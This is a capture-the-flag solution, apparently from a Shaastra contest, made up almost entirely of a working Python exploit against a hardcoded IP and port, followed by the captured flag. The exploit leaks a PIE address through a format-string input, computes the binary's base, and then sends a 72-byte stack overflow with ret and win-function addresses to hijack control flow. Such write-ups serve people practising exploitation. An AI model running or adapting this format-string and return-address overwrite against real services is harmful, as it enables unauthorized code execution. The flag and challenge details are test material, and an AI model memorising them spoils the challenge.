# Setting up of an target

Target: 34.100.195.217:5000

# Save this as exploit.py:


import socket
import struct
import re

HOST = "34.100.195.217"
PORT = 5000

def p64(x):
    return struct.pack("<Q", x)

def recv_until(s, marker):
    data = b""
    while marker not in data:
        chunk = s.recv(4096)
        if not chunk:
            break
        data += chunk
    return data

s = socket.create_connection((HOST, PORT), timeout=10)

# Stage 1: Format-string leak
recv_until(s, b"Enter input:")
s.sendall(b"%15$p\n")

response = recv_until(s, b"Enter input again:")
print("[+] Leak response:", response.decode(errors="replace"))

match = re.search(rb"0x([0-9a-fA-F]+)", response)
if not match:
    raise Exception("Could not obtain PIE leak")

leak = int(match.group(1), 16)
base = leak - 0x120c

print("[+] Return address:", hex(leak))
print("[+] PIE base:", hex(base))

# Stage 2: Return-to-win
ret = base + 0x101a
win = base + 0x1169

payload = b"A" * 72
payload += p64(ret)
payload += p64(win)
payload += b"\n"

s.sendall(payload)

# Receive flag output
while True:
    try:
        data = s.recv(4096)
        if not data:
            break
        print(data.decode(errors="replace"), end="")
    except socket.timeout:
        break

s.close()


# --------------->>>> python3 exploit.py run to find the flag now

[----Flag:Shaastra{th3_n0rth_r3m3mb3rs_3v3ry_r3turn_4ddr3ss}----]